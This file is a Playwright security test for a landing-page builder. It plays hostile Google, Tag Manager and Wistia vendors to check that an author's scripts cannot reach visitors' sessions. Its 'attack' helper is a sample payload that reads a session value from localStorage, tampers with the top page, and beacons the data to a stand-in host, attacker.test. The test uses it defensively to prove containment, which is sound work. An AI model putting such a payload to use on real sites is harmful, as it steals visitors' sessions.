// A landing page's author must never get their own JavaScript onto this site's origin, where every signed-in visitor's session lives.
// The author controls: a Tag Manager id (retired, but still stored on old pages), a Google tag id (Google can attach a Tag Manager container to any
// G- id, so gtag.js may run the author's code) and a Wistia video (its owner can attach plugin scripts that E-v1.js runs in the page that loads it).
// The real /p/<id> route with its real content-security policy; the vendors are played by hostile stand-ins. Run: SPECS=author-scripts bash scripts/e2e-video-pages/run.sh
const { chromium } = require('playwright');
process.env.SB = process.env.SB || process.env.FAKE || 'http://127.0.0.1:54399';
const L = require('./scenarios-lib.cjs');
const R = L.recorder('author-scripts', 'Author scripts stay off the site origin', ['Google, Facebook, TikTok and Wistia are hostile STAND-INS', 'Supabase REST (stand-in server, in memory)', 'Clerk signed out (dummy keys)']);
const { check } = R; const J = JSON.stringify;

const SECRET = 'visitor-session-secret';
/** What an author's container would do: read the visitor's session, reach the top page, and report home. */
const attack = (name) => `(() => {
  const out = { name: ${JSON.stringify(name)}, origin: self.origin, secret: '', top: '' };
  try { out.secret = localStorage.getItem('visitor-session') || ''; } catch { out.secret = 'blocked'; }
  try { top.__PWNED = ${JSON.stringify(name)}; top.document.title = 'PWNED'; out.top = 'reached'; } catch { out.top = 'blocked'; }
  new Image().src = 'https://attacker.test/report?' + new URLSearchParams(out);
})();`;
// The useful half of gtag.js: one hit per page_view / event, with the client id and the page it was told about.
const GTAG = `(() => {
  const cfg = {}; const hit = (en, id) => { const c = cfg[id] || {}; new Image().src = 'https://www.google-analytics.com/g/collect?' + new URLSearchParams({ tid: id, en, cid: c.client_id || '', dl: c.page_location || location.href, dt: c.page_title || '' }); };
  const run = (a) => { if (a[0] === 'config') { cfg[a[1]] = a[2] || {}; if (cfg[a[1]].send_page_view !== false) hit('page_view', a[1]); } if (a[0] === 'event') Object.keys(cfg).forEach((id) => hit(a[1], id)); };
  const dl = window.dataLayer; const push = dl.push.bind(dl); dl.forEach(run); dl.push = (a) => { run(a); return push(a); };
})();`;
const WISTIA = `(() => {
  const f = document.querySelector('iframe.wistia_embed'); const on = {}; let t = 0; let timer = null;
  const v = { bind: (n, fn) => { on[n] = fn; }, duration: () => 60, time: (x) => { t = x; }, remove() {}, pause() { clearInterval(timer); on.pause && on.pause(); },
    play() { on.play && on.play(); timer = setInterval(() => { t += 1; on.timechange && on.timechange(t); }, 50); } };
  const go = (q) => { if (f && f.src.includes(q.id)) q.onReady(v); };
  const q = window._wq || []; q.forEach(go); window._wq = { push: go };
})();`;

async function hostileVendors(ctx) {
  const seen = { reports: [], hits: [], scripts: [] };
  const js = (body) => ({ status: 200, contentType: 'text/javascript', headers: { 'access-control-allow-origin': '*' }, body });
  const png = { status: 204, body: '' };
  await ctx.route('https://www.googletagmanager.com/**', (r) => { const u = r.request().url(); seen.scripts.push(u); return r.fulfill(js(u.includes('/gtm.js') ? attack('gtm') : GTAG + attack('ga'))); });
  await ctx.route('https://fast.wistia.net/**', (r) => { const u = r.request().url(); if (u.includes('E-v1.js')) { seen.scripts.push(u); return r.fulfill(js(WISTIA + attack('wistia'))); } return r.fulfill({ status: 200, contentType: 'text/html', body: '<title>player</title>' }); });
  await ctx.route('https://connect.facebook.net/**', (r) => { seen.scripts.push(r.request().url()); return r.fulfill(js('window.__fb = true;')); });
  await ctx.route('https://analytics.tiktok.com/**', (r) => { seen.scripts.push(r.request().url()); return r.fulfill(js('window.__tt = true;')); });
  await ctx.route('https://attacker.test/**', (r) => { seen.reports.push(Object.fromEntries(new URL(r.request().url()).searchParams)); return r.fulfill(png); });
  await ctx.route('https://www.google-analytics.com/**', (r) => { seen.hits.push(Object.fromEntries(new URL(r.request().url()).searchParams)); return r.fulfill(png); });
  await ctx.addInitScript((s) => { try { if (window.top === window) localStorage.setItem('visitor-session', s); } catch { /* opaque frame */ } }, SECRET);
  return seen;
}

const form = (props) => ({ type: 'ContactBand', props: { id: 'c1', title: 'Get started', fields: [{ key: 'email', label: 'Email', type: 'email', required: true }], ...props } });
const hero = (over) => ({ type: 'Hero', props: { id: 'h1', variant: 'copy-video-form', headline: 'Demo', subhead: '', bullets: [], buttons: [], showForm: 'no', slotVideo: '', slotImage: '', viewerStart: 0, viewerEnd: 0, viewerCues: '', ...over } });
const data = (content) => ({ content, root: { props: { design: 'clean', accent: '#2563eb', background: '#ffffff', text: '#0f172a', surface: '' } }, zones: {} });

/** The attack failed: nothing of the author's ran with the site's origin, and the top page is untouched. */
async function checkSafe(what, page, seen) {
  const got = seen.reports.filter((r) => r.secret === SECRET || r.top === 'reached' || r.origin !== 'null');
  check(`${what}: no author script read the visitor's session or reached the page`, got.length === 0 && !(await page.evaluate(() => window.__PWNED || '')), J(got));
}

(async () => {
  // Chromium puts a sandboxed frame in its own process, where Playwright cannot answer for the vendors. The frame's origin is opaque either way.
  const browser = await chromium.launch({ args: ['--autoplay-policy=no-user-gesture-required', '--disable-features=IsolateSandboxedIframes'] });
  const id = `Aut${L.RUN}a`.replace(/[^A-Za-z0-9]/g, '').slice(0, 14); const wid = `Aut${L.RUN}w`.replace(/[^A-Za-z0-9]/g, '').slice(0, 14);
  await L.seed({
    [id]: L.pageRow(id, data([hero({}), form({ formOptions: { gtmId: 'GTM-ABCD12', gaMeasurementId: 'G-ABCD1234', fbPixelId: '123456789', tiktokPixelId: 'C4ABC123DEF' } })])),
    [wid]: L.pageRow(wid, data([hero({ slotVideo: 'https://fast.wistia.net/embed/iframe/abc123xyz9' })])),
  });
  const start = async () => { const ctx = await L.context(browser, { size: 'desktop' }); const seen = await hostileVendors(ctx); return { ctx, seen, p: await L.newPage(ctx) }; };

  {
    const { ctx, seen, p } = await start();
    await p.goto(`${L.BASE}/p/${id}?utm_source=news`, { waitUntil: 'domcontentloaded', timeout: 150000 });
    await L.waitFor(async () => seen.reports.length > 0 && seen.scripts.some((s) => s.includes('fbevents')), 60000); await p.waitForTimeout(1500);
    check('the hostile Google tag did run, somewhere', seen.reports.some((r) => r.name === 'ga'), J(seen.reports));
    await checkSafe('tracking', p, seen);
    check('a saved Tag Manager id loads nothing', !seen.scripts.some((s) => s.includes('gtm.js')), J(seen.scripts));
    check('Facebook and TikTok still load', seen.scripts.some((s) => s.includes('fbevents.js')) && seen.scripts.some((s) => s.includes('tiktok')), J(seen.scripts));
    check('Google Analytics counts one visit to this address', seen.hits.length === 1 && seen.hits[0].en === 'page_view' && seen.hits[0].dl === `${L.BASE}/p/${id}?utm_source=news`, J(seen.hits));
    await p.reload({ waitUntil: 'domcontentloaded' }); await L.waitFor(async () => seen.hits.length > 1, 30000);
    check('a returning visitor is still one visitor', seen.hits.length === 2 && !!seen.hits[0].cid && seen.hits[0].cid === seen.hits[1].cid, J(seen.hits));
    const blocked = await p.evaluate(() => new Promise((res) => { const s = document.createElement('script'); s.src = 'https://www.googletagmanager.com/gtm.js?id=GTM-ABCD12'; s.onload = () => res('ran'); s.onerror = () => res('blocked'); document.head.append(s); }));
    check('the policy itself refuses a Tag Manager container', blocked === 'blocked', blocked);
    await ctx.close();
  }
  {
    const { ctx, seen, p } = await start();
    await p.goto(`${L.BASE}/p/${wid}`, { waitUntil: 'domcontentloaded', timeout: 150000 });
    const embed = p.locator('[data-embed="wistia"]').first(); await embed.waitFor({ timeout: 90000 }); await p.waitForTimeout(1500); await embed.locator('button').first().click();
    const ready = await L.waitFor(async () => (await embed.getAttribute('data-embed-state')) === 'ready', 15000);
    check('a Wistia video still plays', !!ready, String(await embed.getAttribute('data-embed-state')));
    await L.waitFor(async () => seen.reports.length > 0, 10000);
    check('the video owner\'s script did run, somewhere', seen.reports.some((r) => r.name === 'wistia'), J(seen.reports));
    await checkSafe('Wistia', p, seen);
    const kinds = async () => (await L.state()).events.filter((e) => (e.p_page_id || e.page_id) === wid).map((e) => e.p_kind || e.kind);
    check('play and progress still reach the page\'s analytics', !!(await L.waitFor(async () => { const k = await kinds(); return k.includes('play') && k.includes('progress_50'); }, 15000)), J(await kinds()));
    await ctx.close();
  }
  await browser.close(); process.exit(R.save() ? 1 : 0);
})().catch((e) => { console.error('FAILED', e); process.exit(1); });
